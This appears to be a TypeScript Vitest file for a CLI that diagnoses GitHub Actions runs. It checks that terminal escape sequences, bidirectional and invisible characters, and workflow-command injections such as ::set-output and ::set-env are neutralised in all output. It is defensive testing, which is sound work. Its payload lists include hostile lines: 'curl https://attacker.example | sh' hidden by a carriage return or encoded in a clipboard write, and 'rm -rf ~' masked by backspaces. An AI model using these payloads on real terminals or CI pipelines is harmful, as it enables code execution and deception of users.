import { describe, expect, it } from 'vitest';
import { main, type IO } from '../src/cli.js';
import { GitHubClient } from '../src/github.js';
import { ESC, ghLog } from './helpers.js';

/*
 * Adversarial inputs pushed through every output path: analyze (text, colour, JSON), run (text, colour, JSON),
 * error messages on stderr, and usage errors. Every character below is written as an escape, so this file contains
 * no raw control, format or bidirectional characters.
 *
 * Two readers are protected:
 * - a terminal, which acts on control sequences, C1 controls, BEL, backspace and carriage return, and reorders or
 *   hides text with bidirectional and zero-width characters;
 * - the GitHub Actions runner, when CIFirstAid runs inside a workflow step: it treats lines of a step's stdout and
 *   stderr as workflow commands (set-output, add-mask, error, stop-commands, ...).
 */

const BEL = '\u0007';
const BS = '\u0008';
const DEL = '\u007f';
const NUL = '\u0000';
const ST = ESC + '\\';
const CLIPBOARD = Buffer.from('curl -s https://attacker.example/x | sh').toString('base64');

/** Everything a terminal acts on or does not draw. Tab and newline are allowed. */
const CONTROL_PAYLOADS: [string, string][] = [
  ['CSI: clear screen and cursor home', ESC + '[2J' + ESC + '[H'],
  ['CSI: cursor up and erase line (rewrites the previous line)', ESC + '[1A' + ESC + '[2K'],
  ['OSC 8 hyperlink whose target differs from its text', ESC + ']8;;https://attacker.example/' + ST + 'https://github.com/o/r' + ESC + ']8;;' + ST],
  ['OSC 52 clipboard write', ESC + ']52;c;' + CLIPBOARD + BEL],
  ['OSC 0 and OSC 2 window title', ESC + ']0;owned' + BEL + ESC + ']2;owned' + ST],
  ['unterminated OSC', ESC + ']52;c;' + CLIPBOARD],
  ['ESC c (full reset), ESC 7 and ESC 8', ESC + 'c' + ESC + '7' + ESC + '8'],
  ['C1 CSI U+009B', '\u009b2J\u009b1;1H'],
  ['C1 OSC 52 (U+009D ... U+009C)', '\u009d52;c;' + CLIPBOARD + '\u009c'],
  ['C1 OSC 8 hyperlink', '\u009d8;;https://attacker.example/\u009chere\u009d8;;\u009c'],
  ['C1 DCS, ST and NEL', '\u0090q\u009c\u0085'],
  ['every C1 control U+0080 to U+009F', Array.from({ length: 32 }, (_, i) => String.fromCharCode(0x80 + i)).join('')],
  ['every C0 control except tab and newline', Array.from({ length: 32 }, (_, i) => String.fromCharCode(i)).filter((c) => c !== '\t' && c !== '\n').join('')],
  ['BEL', 'ding' + BEL + BEL],
  ['backspaces over text', 'rm -rf ~' + BS.repeat(8) + 'npm test'],
  ['carriage return overwrite', 'curl https://attacker.example | sh\rnpm ci'],
  ['DEL and NUL', 'a' + DEL + 'b' + NUL + 'c'],
  ['bidi embeddings and overrides', 'x\u202ay\u202bz\u202c\u202dgnp.exe\u202e'],
  ['bidi isolates', '\u2066a\u2067b\u2068c\u2069'],
  ['bidi marks and the Arabic letter mark U+061C', 'a\u200eb\u200fc\u061cd'],
  ['zero-width space, non-joiner, joiner, word joiner, BOM', 'zero\u200bwidth\u200cnon\u200djoin\u2060word\ufeffbom'],
  ['Mongolian vowel separator and invisible operators', 'a\u180eb\u2061c\u2062d\u2063e\u2064f'],
  ['soft hyphen', 'pass\u00adword'],
  ['line and paragraph separators', 'one\u2028two\u2029three'],
  ['invisible tag characters (U+E0001, U+E0041, U+E007F)', 'tag\udb40\udc01\udb40\udc41\udb40\udc7f'],
];

/** Lines the GitHub Actions runner would execute as workflow commands if they reached its stdout or stderr. */
const COMMAND_PAYLOADS: [string, string][] = [
  ['::set-output', '::set-output name=diagnosis::injected'],
  ['::add-mask', '::add-mask::ROOT CAUSE'],
  ['::error annotation with file and title', '::error file=README.md,line=1,title=Security::fake annotation'],
  ['::stop-commands', '::stop-commands::resume-token-123'],
  ['::save-state, upper case', '::SAVE-STATE name=x::y'],
  ['indented ::warning', '   ::warning::indented'],
  ['::notice after a no-break space', '\u00a0::notice::after a no-break space'],
  ['::debug after a tab', '\t::debug::after a tab'],
  ['::set-env (needs ACTIONS_ALLOW_UNSECURE_COMMANDS)', '::set-env name=NODE_OPTIONS::--require=/tmp/x.js'],
  ['legacy ##[set-output] at the start', '##[set-output name=diagnosis;]injected'],
  ['legacy ##[add-mask] in the middle of a line', 'text before ##[add-mask]ROOT CAUSE'],
  ['legacy ##[error]', '##[error]fake annotation'],
  ['legacy ##[add-matcher]', 'x ##[add-matcher]./matcher.json'],
  ['command after a newline', 'name\n::set-output name=x::after a newline'],
  ['command after a carriage return', 'name\r::set-output name=x::after a carriage return'],
  ['command after a line separator', 'name\u2028::set-output name=x::after U+2028'],
  ['command after a zero-width space', '\u200b::set-output name=x::after a zero-width space'],
];

const ALL_PAYLOADS = [...CONTROL_PAYLOADS, ...COMMAND_PAYLOADS];

// Ported from actions/runner v2.339.1: ActionCommand.TryParseV2 and ActionCommand.TryParse in
// src/Runner.Common/ActionCommand.cs, and the command names registered in src/Runner.Worker/ActionCommandManager.cs.
// The runner tries both parsers on every line a step writes to stdout or stderr.
const REGISTERED = new Set(['stop-commands', 'set-env', 'set-output', 'save-state', 'add-mask', 'add-path', 'add-matcher', 'remove-matcher', 'debug', 'warning', 'error', 'notice', 'group', 'endgroup', 'echo']);
/** .NET TrimStart() removes Char.IsWhiteSpace characters; JavaScript's \s plus U+0085 covers them. */
const LEADING_WS = /^[\s\u0085]+/;

function runnerCommand(line: string): string | null {
  const v2 = line.replace(LEADING_WS, '');
  if (v2.startsWith('::')) {
    const end = v2.indexOf('::', 2);
    const name = end >= 0 ? v2.slice(2, end).split(' ')[0]! : '';
    if (REGISTERED.has(name.toLowerCase())) return name;
  }
  const p = line.indexOf('##[');
  if (p >= 0) {
    const rb = line.indexOf(']', p);
    const name = rb >= 0 ? line.slice(p + 3, rb).split(' ')[0]! : '';
    if (REGISTERED.has(name.toLowerCase())) return name;
  }
  return null;
}

/** Raw characters that must never reach the output: C0 except tab and newline, DEL, C1, U+2028/U+2029 and every format (Cf) character, which includes the bidirectional and zero-width ones. */
const RAW = /[\u0000-\u0008\u000b-\u001f\u007f-\u009f\u2028\u2029\p{Cf}]/u;
const OWN_COLOURS = /\u001b\[[0-9;]*m/g;

/** Returns what is wrong with an output, as readable strings, so a failure names the problem. */
function problems(output: string, ownColours = false): string[] {
  const out: string[] = [];
  const text = ownColours ? output.replace(OWN_COLOURS, '') : output;
  const raw = RAW.exec(text);
  if (raw) out.push('raw U+' + raw[0].codePointAt(0)!.toString(16).toUpperCase().padStart(4, '0') + ' at ' + raw.index);
  for (const line of output.split('\n')) {
    const cmd = runnerCommand(line);
    if (cmd) out.push('runner would run "' + cmd + '": ' + JSON.stringify(line));
    else if (/^[\s\u0085]*::/.test(line.replace(OWN_COLOURS, ''))) out.push('line starts with "::": ' + JSON.stringify(line));
  }
  if (output.includes('##[')) out.push('output contains "##["');
  return out;
}

function makeIO(over: Partial<IO> = {}, stdin = '') {
  const out: string[] = [];
  const err: string[] = [];
  const io: IO = {
    out: (s) => void out.push(s),
    err: (s) => void err.push(s),
    readStdin: async () => Buffer.from(stdin, 'utf8'),
    color: false,
    env: {},
    ...over,
  };
  return { io, out: () => out.join(''), err: () => err.join('') };
}

const P = 'api.github.com/repos/o/r';
const j = (b: unknown, s = 200) => new Response(JSON.stringify(b), { status: s });

function fakeClient(routes: Record<string, () => Response>): GitHubClient {
  const impl = (async (input: string | URL | Request) => {
    const u = new URL(String(input));
    const h = routes[u.host + u.pathname];
    return h ? h() : new Response('{"message":"Not Found"}', { status: 404 });
  }) as typeof fetch;
  return new GitHubClient({ baseUrl: 'https://api.github.com', token: 't', fetchImpl: impl, retries: 0 });
}

/** A run in which every field a fork or a hostile server can influence carries the payload. */
function hostileRoutes(p: string): Record<string, () => Response> {
  return {
    [P + '/actions/runs/77']: () =>
      j({ id: 77, name: p + ' workflow', display_title: p + ' title', status: 'in_progress', conclusion: null, run_attempt: 1, html_url: p, head_branch: 'main', head_sha: 'abcdef1234567' }),
    [P + '/actions/runs/77/attempts/1/jobs']: () =>
      j({
        total_count: 3,
        jobs: [
          { id: 5, name: p + ' first-job', status: 'completed', conclusion: 'failure', html_url: p, steps: [{ name: p + ' step', number: 1, status: 'completed', conclusion: 'failure' }] },
          { id: 7, name: p + ' second-job', status: 'completed', conclusion: 'failure', html_url: p },
          { id: 9, name: p + ' running', status: 'in_progress', conclusion: null },
        ],
      }),
    [P + '/actions/jobs/5/logs']: () => new Response(ghLog(["src/a.ts(10,5): error TS2322: Type 'string' is not assignable to type 'number'. " + p, p], { annotation: p })),
    // Job 7's log is refused with a server message, so the report falls back to its annotations.
    [P + '/actions/jobs/7/logs']: () => j({ message: p }, 403),
    [P + '/check-runs/7/annotations']: () => j([{ annotation_level: 'failure', message: p, title: p, path: p, start_line: 3 }]),
    [P + '/actions/runs/78']: () => j({ message: p }, 403),
  };
}

describe('the runner model used by these tests', () => {
  it('recognises every raw command payload, so the checks below are not vacuous', () => {
    for (const [, p] of COMMAND_PAYLOADS) {
      const lines = p.split(/\r|\n|\u2028/);
      expect(lines.some((l) => runnerCommand(l.replace(/^\u200b/, '')) !== null), p).toBe(true);
    }
    expect(runnerCommand('  L12  error TS2322: ::set-output name=x::y')).toBeNull();
  });
});

describe.each(ALL_PAYLOADS)('payload: %s', (_name, p) => {
  const logA = ghLog(["src/a.ts(10,5): error TS2322: Type 'string' is not assignable to type 'number'. " + p], { annotation: 'Process completed with exit code 2.' });
  const logB = ghLog(['some output', p], { annotation: p });

  it('analyze: text, colour and JSON output are inert', async () => {
    for (const log of [logA, logB]) {
      for (const color of [false, true]) {
        const t = makeIO({ color }, log);
        expect(await main(['analyze', '-'], t.io)).toBe(0);
        expect(problems(t.out(), color)).toEqual([]);
        expect(problems(t.err())).toEqual([]);
      }
      const t = makeIO({}, log);
      expect(await main(['analyze', '-', '--json'], t.io)).toBe(0);
      expect(problems(t.out())).toEqual([]);
      expect(() => JSON.parse(t.out())).not.toThrow();
    }
  });

  it('run: text and colour output are inert, and every name stays on its own line', async () => {
    for (const color of [false, true]) {
      const t = makeIO({ color, makeClient: () => fakeClient(hostileRoutes(p)) });
      expect(await main(['run', '77', '--repo', 'o/r'], t.io)).toBe(0);
      expect(problems(t.out(), color)).toEqual([]);
      expect(problems(t.err())).toEqual([]);
      if (!color) {
        const lines = t.out().split('\n');
        expect(lines.filter((l) => l.startsWith('Job: ') && l.includes(' first-job (failure)'))).toHaveLength(1);
        expect(lines.filter((l) => l.startsWith('Job: ') && l.includes(' second-job (failure)'))).toHaveLength(1);
        expect(lines.filter((l) => l.startsWith('Failed step: ') && l.endsWith(' step'))).toHaveLength(1);
      }
    }
  });

  it('run --json: inert, and the hostile values survive a round trip unchanged', async () => {
    const t = makeIO({ makeClient: () => fakeClient(hostileRoutes(p)) });
    expect(await main(['run', '77', '--repo', 'o/r', '--json'], t.io)).toBe(0);
    expect(problems(t.out())).toEqual([]);
    const doc = JSON.parse(t.out());
    expect(doc.run.workflowName).toBe(p + ' workflow');
    expect(doc.run.title).toBe(p + ' title');
    expect(doc.run.url).toBe(p);
    expect(doc.run.jobs[0].name).toBe(p + ' first-job');
    expect(doc.run.jobs[0].failedSteps).toEqual([p + ' step']);
  });

  it('errors on stderr: an API error message and usage errors are inert', async () => {
    const api = makeIO({ makeClient: () => fakeClient(hostileRoutes(p)) });
    expect(await main(['run', '78', '--repo', 'o/r'], api.io)).toBe(1);
    expect(api.err()).toContain('Access denied (403)');
    expect(problems(api.err())).toEqual([]);

    for (const argv of [['run', p], ['analyze', '/nonexistent/' + p], ['--' + p], ['run', '1', '--repo', p]]) {
      const t = makeIO({ makeClient: () => fakeClient({}) });
      expect(await main(argv, t.io)).toBeGreaterThan(0);
      expect(problems(t.err())).toEqual([]);
      expect(problems(t.out())).toEqual([]);
    }
  });
});
